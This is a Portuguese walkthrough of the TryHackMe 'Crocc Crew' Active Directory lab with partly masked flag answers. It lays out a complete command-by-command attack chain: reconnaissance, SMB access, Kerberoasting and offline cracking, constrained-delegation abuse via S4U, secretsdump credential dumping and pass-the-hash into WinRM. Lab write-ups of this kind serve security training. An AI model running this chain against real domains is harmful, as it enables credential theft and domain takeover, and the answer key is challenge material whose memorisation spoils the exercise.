# Crocc Crew — guia de resolução

Sala: [Crocc Crew](https://tryhackme.com/room/crocccrew) · Categoria: Active Directory · Dificuldade: Insane

Conecte a Kali local à VPN do TryHackMe, inicie apenas a Lab Machine e anote o IP. A primeira tarefa contém cinco confirmações de conexão, sem campos de resposta textual. A segunda pede cinco respostas: quatro flags e o nome de uma conta plantada.

## 1. Reconhecer o controlador de domínio

Faça uma varredura dos serviços e observe as portas de DNS, Kerberos, LDAP, SMB, RDP, HTTP e WinRM. Use o nome do domínio e do controlador revelados pelos serviços nas etapas seguintes.

```bash
nmap -Pn -sV -p 53,80,88,135,139,389,445,3389,5985 <IP>
curl -s http://<IP>/robots.txt
curl -s http://<IP>/db-config.bak
```

O arquivo `robots.txt` aponta para um backup de configuração e uma página de backdoor. O backup mostra credenciais do banco de dados; documente-as, mas siga pela enumeração do domínio. Abra também a tela de entrada do RDP e observe o papel de parede: a anotação nela fornece uma conta de visitante e sua senha.

## 2. Encontrar a primeira flag e a conta plantada

Use as credenciais de visitante para listar os compartilhamentos SMB. O compartilhamento `Home` contém `user.txt`. Leia o arquivo e registre a primeira resposta.

```bash
smbclient -L //<IP> -U '<VISITANTE>'
smbclient //<IP>/Home -U '<VISITANTE>'
# Dentro do smbclient: ls; more user.txt
```

Consulte o LDAP autenticado. Procure contas com nomes incompatíveis com a lista comum de funcionários: uma delas identifica o backdoor plantado. Examine também contas de serviço com `servicePrincipalName`, `TRUSTED_TO_AUTH_FOR_DELEGATION` e `msDS-AllowedToDelegateTo`.

```bash
ldapdomaindump <IP> -u '<DOMINIO>\<VISITANTE>' -p '<SENHA_VISITANTE>'
ldapsearch -x -H ldap://<IP> -D '<DOMINIO>\<VISITANTE>' -W \
  -b 'DC=COOCTUS,DC=CORP' \
  '(objectClass=user)' sAMAccountName servicePrincipalName msDS-AllowedToDelegateTo
```

## 3. Recuperar a senha da conta de serviço

Peça um ticket de serviço Kerberos para a conta que possui SPN e delegação. Salve o hash TGS e teste-o offline com a lista `rockyou`. Confirme os destinos de delegação e se a conta tem transição de protocolo.

```bash
impacket-GetUserSPNs '<DOMINIO>/<VISITANTE>:<SENHA_VISITANTE>' \
  -dc-ip <IP> -request -outputfile tgs.txt
john --wordlist=/usr/share/wordlists/rockyou.txt tgs.txt
john --show tgs.txt
impacket-findDelegation '<DOMINIO>/<CONTA_SERVICO>:<SENHA_SERVICO>' -dc-ip <IP>
```

O ponto decisivo é a combinação de SPN com **constrained delegation** e **protocol transition**. A senha fraca permite obter a conta de serviço; a delegação permite solicitar um ticket em nome de `Administrator` para o SPN autorizado.

## 4. Obter acesso administrativo

Use `impacket-getST` para executar S4U2Self e S4U2Proxy. O SPN precisa corresponder exatamente ao valor anunciado pelo LDAP ou por `findDelegation`; nesta sala ele usa uma classe de serviço incomum. Exporte o cache Kerberos e resolva o nome do controlador para o IP do laboratório antes de chamar `secretsdump`.

```bash
impacket-getST -spn '<SPN_DELEGADO>' -impersonate Administrator \
  '<DOMINIO>/<CONTA_SERVICO>:<SENHA_SERVICO>' -dc-ip <IP>
export KRB5CCNAME="$PWD/Administrator.ccache"
sudo sh -c 'printf "%s %s\n" "<IP>" "DC.COOCTUS.CORP" >> /etc/hosts'
impacket-secretsdump -k -no-pass DC.COOCTUS.CORP
```

Identifique no dump o hash NTLM do `Administrator` do **domínio**. Use-o em uma sessão WinRM e verifique a identidade antes de coletar as demais flags.

```bash
evil-winrm -i <IP> -u Administrator -H '<HASH_NTLM_ADMIN_DOMINIO>'
# No PowerShell remoto:
whoami
Get-Content C:\Shares\Home\priv-esc.txt
Get-Content C:\Shares\Home\priv-esc-2.txt
Get-Content C:\PerfLogs\Admin\root.txt
```

O arquivo `user.txt` contém a flag de usuário. A conta plantada vem da enumeração LDAP. Os dois arquivos `priv-esc` contêm as flags dos usuários privilegiados; `root.txt` encerra a sala. Copie cada valor integralmente, preservando maiúsculas, pontuação e os três pontos quando aparecerem.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | T2 - User flag | `THM{Gu3...}` |
| - | 2 | T2 - conta plantada | `adm...` |
| - | 3 | T2 - Privileged User's flag | `THM{0n-...}` |
| - | 4 | T2 - Second Privileged User's flag | `THM{Wh4...}` |
| - | 5 | T2 - Root flag | `THM{Cr0...}` |

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
